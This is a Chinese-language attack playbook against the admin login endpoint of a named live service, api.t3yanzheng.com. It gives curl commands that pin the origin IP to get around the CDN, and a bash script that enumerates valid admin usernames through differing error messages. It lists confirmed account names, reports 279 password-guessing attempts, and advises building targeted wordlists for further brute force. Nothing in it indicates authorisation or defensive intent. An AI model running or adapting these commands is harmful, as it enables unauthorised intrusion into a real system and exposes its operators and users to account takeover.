# T3网络验证 后台登录 —— 用户名枚举 oracle 复现

## 结论概述
`POST https://api.t3yanzheng.com/admin/login`（JSON）是一个无验证码的差异化报错登录口：
服务端把「用户不存在 / 密码不正确 / 密码不能低于6字符」用不同 msg 明文返回，
等于免费提供用户名存在性 oracle，同时泄露口令长度策略（>=6）。
用途：弱口令爆破前的目标收敛——先把上万候选压到几个确定存在的账号。

## 前置条件
- 能直连源站。**必须固定解析**，避免落到 CDN 边缘：
  `--resolve api.t3yanzheng.com:443:<源站IP>`（本例实测源站 38.22.95.6）
- 有外网代理环境时加 `https_proxy=<proxy>`（代理可用则无需 --resolve 的绕行意义，但仍建议钉 IP 保持一致性）
- 请求头固定 `Content-Type: application/json`；**不需要** Cookie / token / Referer / Origin
- 无验证码、无图形/滑块、无频控拦截（实测 279 次连续尝试无异常）

## 1. 基线：确认接口可达且无验证码前置
```bash
IP=38.22.95.6
curl -sk --resolve api.t3yanzheng.com:443:$IP \
  -X POST https://api.t3yanzheng.com/admin/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin999","password":"zzzzzz9"}'
# {"code":400,"msg":"密码不正确"}    <- 接口正常，账号存在，且没有先要验证码
```

## 2. 三态判据（按 msg 严格判定，别看 code，全是 400）
| msg | 含义 | 动作 |
|---|---|---|
| `用户不存在` | 用户名无效 / 格式对但无此账号 | 丢弃 |
| `密码不正确` | **账号有效** | 记入 hits.txt，进入弱口令阶段 |
| `密码不能低于6字符` | 口令长度校验先于用户判定执行 | 换 >=6 位口令重打；同时泄露口令策略 |
| 用户名 `<5 字符` / 含特殊字符的独立消息 | 格式不合法 | 先规范候选格式 |

注意：口令过短时**看不到**用户是否存在（长度校验先跑），批量时统一用 >=6 位错口令，
例如固定 `zzzzzz9`，确保走到用户判定分支。

## 3. 批量枚举脚本
```bash
#!/bin/bash
IP="${1:-38.22.95.6}"
LIST="${2:-users.txt}"          # 一行一个候选用户名
OUT="hits.txt"; : > "$OUT"
while read -r u; do
  [ -z "$u" ] && continue
  r=$(curl -sk --resolve api.t3yanzheng.com:443:$IP \
        -X POST https://api.t3yanzheng.com/admin/login \
        -H 'Content-Type: application/json' \
        -d "{\"username\":\"$u\",\"password\":\"zzzzzz9\"}")
  printf '%s\t%s\n' "$u" "$r"
  case "$r" in
    *'"msg":"密码不正确"'*)     echo "$u" >> "$OUT" ;;
    *'"msg":"用户不存在"'*)     : ;;
    *'密码不能低于6字符'*)      echo "$u" >> "$OUT" ;;   # 至少格式+长度过了，重打一次
    *)                          echo "$u  ?? $r" >&2 ;;
  esac
  sleep 0.5
done < "$LIST"
echo "== hits =="; cat "$OUT"
```

## 4. 结果使用
- 把 `hits.txt` 作为**唯一目标集**，再上口令字典（同一接口、同一判据：`密码不正确`=继续，出现别的东西=看 msg）。
- 本目标实测已验证存在的后台账号：`t3yanzheng`、`administrator`、`admin123`、`admin999`
  （均为「合法格式 + 已知用户 + 错口令 → 密码不正确」判出）。
- 爆破侧教训：96 条常见词表 × 3 账号共 279 次尝试全为 `密码不正确`、0 命中、成功登录前无 `Set-Cookie`，
  说明该后台口令强度不低，小字典打不动，枚举成果主要用于定向/定制字典而非直接出货。

## 5. 失败排查
- 全部返回 `用户不存在`（连 admin 也是）→ 解析到了非源站节点，检查 `--resolve` 的 IP 是否失效。
- 全部返回 `密码不能低于6字符` → 口令字段被写成空/短串，检查 JSON 转义。
- 返回 HTML 或 502 → 打到 CDN/前置，未落源站；换 IP 或用代理固定源站。
- 返回 `用户不存在` 但确定账号存在 → 用户名大小写/前后空格被带进 JSON；用 `printf` 生成严格 JSON。
- 429/空响应 → 降速到 1s/请求。

## 相关条目
- 同域名不同面：`t3yanzheng-kami-existence-plaintext-oracle`（/login 与 unbound.php 的**卡密**存在性 oracle，明文 GET，与账号面互不相干）